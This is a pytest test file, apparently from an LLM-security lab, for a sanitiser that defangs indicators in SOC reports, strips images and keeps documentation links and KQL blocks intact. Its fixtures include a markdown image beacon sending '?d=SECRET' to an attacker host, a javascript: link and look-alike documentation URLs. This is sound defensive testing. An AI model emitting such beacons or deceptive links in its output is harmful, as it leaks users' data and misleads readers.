"""Output safety for SOC reports: defang untrusted indicators, no images, docs links kept,
KQL blocks untouched, private (and by default documentation) IPs untouched.

Run from the repository root:
    python -m pytest 02-llm-security/data-leakage -v
"""

import contextlib
import io
from pathlib import Path

import pytest

from aisec_lab import load_lab_module

S = load_lab_module(__file__, "soc_report_sanitiser")


def clean(text, **kw):
    return S.sanitise_report(text, **kw)[0]


def test_urls_are_defanged_and_not_clickable():
    assert clean("see https://x.example/a?b=1") == "see hxxps://x[.]example/a?b=1"
    assert clean("open http://x.example.") == "open hxxp://x[.]example."  # sentence dot stays outside
    assert clean("ftp://files.attacker.example/a") == "fxp://files[.]attacker[.]example/a"


def test_bare_domains_and_email_domains_are_defanged():
    assert clean("sender secure-login.example.com today") == "sender secure-login[.]example[.]com today"
    assert clean("reply-to billing@attacker.example") == "reply-to billing@attacker[.]example"


def test_public_ip_defang_matches_the_house_style_in_lab_mode():
    # The repo may only use reserved ranges, so lab mode treats documentation ranges as public.
    assert clean("callback 203.0.113.5", documentation_ranges_are_examples=False) == "callback 203.0.113[.]5"
    assert clean("v6 2001:db8::5", documentation_ranges_are_examples=False) == "v6 2001[:]db8[:][:]5"


def test_documentation_ranges_stay_as_examples_by_default():
    text = "examples 192.0.2.10, 198.51.100.7, 203.0.113.5 and 2001:db8::1"
    out, stats = S.sanitise_report(text)
    assert out == text and stats.ips_kept == 4 and stats.ips_defanged == 0


@pytest.mark.parametrize("ip", ["10.20.0.5", "172.16.4.1", "192.168.1.10", "127.0.0.1",
                                "169.254.169.254", "100.64.0.9", "fd00::1", "fe80::1"])
def test_private_ips_are_never_defanged(ip):
    assert clean(f"host {ip} seen", documentation_ranges_are_examples=False) == f"host {ip} seen"


def test_not_an_ip_is_left_alone():
    assert clean("build 10.0.19045.3803 at 12:30:45") == "build 10.0.19045.3803 at 12:30:45"
    assert clean("file report.pdf and notes.md") == "file report.pdf and notes.md"


def test_markdown_and_html_images_are_neutralised_with_a_visible_note():
    out, stats = S.sanitise_report(
        "a ![logo](https://cdn.attacker.example/l.png?d=SECRET) b <img src=\"https://t.attacker.example/p.gif\"> "
        "c ![ref][logo1]")
    assert "![" not in out and "<img" not in out
    assert 'alt="logo" src=hxxps://cdn[.]attacker[.]example/l.png?d=SECRET' in out
    assert "html img src=hxxps://t[.]attacker[.]example/p.gif" in out
    assert stats.images_removed == 3


def test_images_from_allowlisted_docs_hosts_are_removed_too():
    out = clean("![diagram](https://learn.microsoft.com/media/x.png)")
    assert out.startswith("[image removed:") and "![" not in out


def test_reference_links_to_docs_stay_clickable():
    link = "[Sign-in logs](https://learn.microsoft.com/azure/azure-monitor/reference/tables/signinlogs)"
    out, stats = S.sanitise_report(f"See {link}.")
    assert out == f"See {link}." and stats.links_kept == 1
    assert clean("[T1566](https://attack.mitre.org/techniques/T1566/)") == "[T1566](https://attack.mitre.org/techniques/T1566/)"
    assert clean("bare https://attack.mitre.org/techniques/T1566/") == "bare https://attack.mitre.org/techniques/T1566/"


@pytest.mark.parametrize("url", [
    "https://learn.microsoft.com.attacker.example/kb",   # look-alike suffix
    "https://attacker.example/?learn.microsoft.com",     # allowlisted name in the query
    "https://learn.microsoft.com@attacker.example/kb",   # userinfo trick
    "http://learn.microsoft.com/kb",                     # not https
])
def test_lookalike_docs_links_are_defanged(url):
    out = clean(f"[docs]({url})")
    assert out.startswith("docs (hxx") and "](" not in out


def test_non_http_links_are_removed():
    assert clean("[click](javascript:alert(1))").startswith("click [link removed: javascript]")


def test_reference_definitions_are_checked_too():
    out = clean("[1]: https://attacker.example/x\n[2]: https://owasp.org/www-project-top-ten/")
    assert out == "[1]: hxxps://attacker[.]example/x\n[2]: https://owasp.org/www-project-top-ten/"


def test_kql_blocks_are_byte_for_byte_untouched():
    kql = ("```kql\nDeviceNetworkEvents\n| where RemoteIP == \"203.0.113.5\" or RemoteUrl has \"evil.example\"\n"
           "| where InitiatingProcessCommandLine has \"https://attacker.example/a\"\n```")
    out, stats = S.sanitise_report(f"Query:\n{kql}\nDone 203.0.113.5", documentation_ranges_are_examples=False)
    assert kql in out and stats.kql_blocks_kept == 1
    assert out.endswith("Done 203.0.113[.]5")


def test_kusto_fence_and_tilde_fence_count_as_kql():
    for kql in ("~~~kusto\nT | where Url has \"x.example\"\n~~~", "```KQL\nT | take 1\n```"):
        assert clean(kql) == kql


def test_other_fenced_blocks_are_sanitised():
    out = clean("```text\ncallback https://attacker.example/c2\n```")
    assert out == "```text\ncallback hxxps://attacker[.]example/c2\n```"


def test_an_unclosed_kql_fence_does_not_shield_what_follows():
    out = clean("```kql\n![x](https://attacker.example/p.png)")
    assert "![" not in out


def test_sanitising_twice_changes_nothing_more():
    once = clean(S.SAMPLE_REPORT, documentation_ranges_are_examples=False)
    assert clean(once, documentation_ranges_are_examples=False) == once


def test_sample_report_end_to_end():
    out, stats = S.sanitise_report(S.SAMPLE_REPORT)
    assert "![" not in out
    assert "[Sign-in logs schema](https://learn.microsoft.com/" in out
    assert "hxxps://login-portal[.]example[.]net/reset?u=alice" in out
    assert "internal relay 10.20.0.5" in out
    assert stats.kql_blocks_kept == 1 and stats.images_removed == 1


def test_readme_contains_the_real_demo_output():
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        S.main()
    lab_mode = buf.getvalue().split("--- lab mode")[1].strip()
    readme = (Path(__file__).resolve().parents[1] / "README.md").read_text(encoding="utf-8")
    assert lab_mode in readme
